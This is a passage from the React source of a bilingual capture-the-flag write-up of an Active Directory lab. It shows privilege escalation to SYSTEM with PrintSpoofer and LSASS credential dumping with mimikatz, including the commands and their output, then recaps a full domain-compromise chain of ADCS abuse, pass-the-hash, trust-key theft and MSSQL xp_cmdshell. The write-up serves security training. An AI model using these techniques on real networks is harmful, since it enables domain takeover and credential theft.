          </>} en={<>The MSSQL process inherits <strong>SeImpersonatePrivilege</strong>, which the usual <em>potato</em>-style attacks can abuse. Apollo&apos;s native <code className="rounded bg-muted px-1">printspoofer</code> module isn&apos;t loaded on this agent (<code className="rounded bg-muted px-1">Task &apos;printspoofer&apos; not loaded</code>), so you need a separately compiled <strong>PrintSpoofer</strong> binary to get past the lab&apos;s EDR layer and spoof a SYSTEM token through the print spooler service.</>} /></p>
          <CodeBlock title={<T fr="Confirmation des privilèges" en="Confirming the privileges" />}>
{`getprivs`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`Impersonation identity enabled privileges:
SeImpersonatePrivilege`}
          </CodeBlock>
          <CodeBlock title={<T fr="Exécution PrintSpoofer" en="Running PrintSpoofer" />}>
{`upload PrintSpoofer.exe
shell PrintSpoofer.exe -c "C:\\Users\\Public\\update.exe"`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`[+] Named pipe listening...
[+] CreateProcessAsUser() OK
→ nouveau callback DC02, integrity_level=4 (SYSTEM)`}
          </CodeBlock>
        </section>

        {/* ── 11. FLAG MYTHIC MASTER ───────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Lock className="size-5 text-primary" />
            11. Flag final : Mythical Master
          </>} en={<><Lock className="size-5 text-primary" /> 11. Final flag: Mythical Master</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            SYSTEM sur DC02, donc sur les deux contrôleurs de domaine du lab. Pour le troisième et dernier flag,
            je relance <strong>mimikatz</strong> avec <code className="rounded bg-muted px-1">sekurlsa::logonpasswords</code>
            pour vider la mémoire LSASS. <strong>WDigest</strong> est activé sur cette machine : le mot de passe
            de <strong>root</strong> traîne en clair dans les credentials mises en cache.
          </>} en={<>SYSTEM on DC02, so on both of the lab&apos;s domain controllers. For the third and last flag, I run <strong>mimikatz</strong> again with <code className="rounded bg-muted px-1">sekurlsa::logonpasswords</code> to dump LSASS memory. <strong>WDigest</strong> is enabled on this machine: <strong>root</strong>&apos;s password sits in cleartext in the cached credentials.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`mimikatz.exe "sekurlsa::logonpasswords" exit`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (extrait)" en="Output (excerpt)" />} result>
{`Authentication Id : 0 ; 123456 (00000000:0001e240)
Session           : Interactive from 1
User Name         : root
Domain            : MYTHICAL-EU
        * Username : root
        * Domain   : MYTHICAL-EU
        * Password : (cleartext, WDigest)`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            Le mot de passe en clair de <strong>root</strong> est le dernier flag du lab.
          </>} en={<><strong>root</strong>&apos;s cleartext password is the lab&apos;s last flag.</>} /></p>
          <RevealFlagBlock title="Flag : Mythical Master" result>
{`REDACTED`}
          </RevealFlagBlock>
        </section>

        {/* ── RECAP ─────────────────────────────────────────────────────── */}
        <section className="rounded-lg border border-border bg-card p-6">
          <h3 className="font-mono font-semibold text-primary"><T fr={<>Récap</>} en={<>Recap</>} /></h3>
          <ul className="mt-2 list-inside list-disc space-y-1 text-sm text-muted-foreground">
            <li><T fr={<><strong>Accès</strong> : beacon Apollo déjà actif (Momo.Ayase@DC01) via C2 Mythic interne</>} en={<><strong>Access</strong>: Apollo beacon already active (Momo.Ayase@DC01) through an internal Mythic C2</>} /></li>
            <li><T fr={<><strong>Flag Backup</strong> : module rsync exposé sans auth → it.kdbx → creds domjoin (keepass4brute)</>} en={<><strong>Backup flag</strong>: rsync module exposed without auth → it.kdbx → domjoin creds (keepass4brute)</>} /></li>
            <li><T fr={<><strong>ESC4→ESC1</strong> : template Machine reconfiguré (StandIn) → certificat altname=Administrator</>} en={<><strong>ESC4→ESC1</strong>: Machine template reconfigured (StandIn) → certificate with altname=Administrator</>} /></li>
            <li><T fr={<><strong>Bypass Full Enforcement</strong> : extension SID (OID 1.3.6.1.4.1.311.25.2) injectée dans la CSR → contourne KDC_ERR_CERTIFICATE_MISMATCH → NTLM Administrator</>} en={<><strong>Full Enforcement bypass</strong>: SID extension (OID 1.3.6.1.4.1.311.25.2) added to the CSR → gets past KDC_ERR_CERTIFICATE_MISMATCH → Administrator NTLM</>} /></li>
            <li><T fr={<><strong>Flag Certified</strong> : SYSTEM DC01 via Invoke-SMBExec en pass-the-hash loopback (PTH local refusé, LSASS protégé)</>} en={<><strong>Certified flag</strong>: SYSTEM on DC01 through Invoke-SMBExec with loopback pass-the-hash (local PTH refused, LSASS protected)</>} /></li>
            <li><T fr={<><strong>Trust</strong> : mimikatz lsadump::trust /patch → clé RC4 mythical-eu.vl ↔ mythical-us.vl</>} en={<><strong>Trust</strong>: mimikatz lsadump::trust /patch → RC4 key mythical-eu.vl ↔ mythical-us.vl</>} /></li>
            <li><T fr={<><strong>Pivot cross-forest</strong> : Rubeus asktgt inter-royaume → énumération AD sur mythical-eu.vl</>} en={<><strong>Cross-forest pivot</strong>: inter-realm Rubeus asktgt → AD enumeration on mythical-eu.vl</>} /></li>
            <li><T fr={<><strong>Credentials hardcodées</strong> : getusers.exe sur le partage dev (DC02) → mot de passe svc_ldap réutilisé par svc_sql</>} en={<><strong>Hardcoded credentials</strong>: getusers.exe on the dev share (DC02) → svc_ldap password reused by svc_sql</>} /></li>
            <li><T fr={<><strong>MSSQL TRUSTWORTHY</strong> : msdb db_owner + TRUSTWORTHY → EXECUTE AS OWNER → sysadmin → xp_cmdshell</>} en={<><strong>MSSQL TRUSTWORTHY</strong>: msdb db_owner + TRUSTWORTHY → EXECUTE AS OWNER → sysadmin → xp_cmdshell</>} /></li>
            <li><T fr={<><strong>SYSTEM DC02</strong> : SeImpersonatePrivilege exploité via PrintSpoofer</>} en={<><strong>SYSTEM on DC02</strong>: SeImpersonatePrivilege abused with PrintSpoofer</>} /></li>
            <li><T fr={<><strong>Flag Mythical Master</strong> : sekurlsa::logonpasswords sur DC02 → mot de passe cleartext de root (WDigest)</>} en={<><strong>Mythical Master flag</strong>: sekurlsa::logonpasswords on DC02 → root&apos;s cleartext password (WDigest)</>} /></li>
          </ul>
        </section>

      </article>
    </div>
  );
}

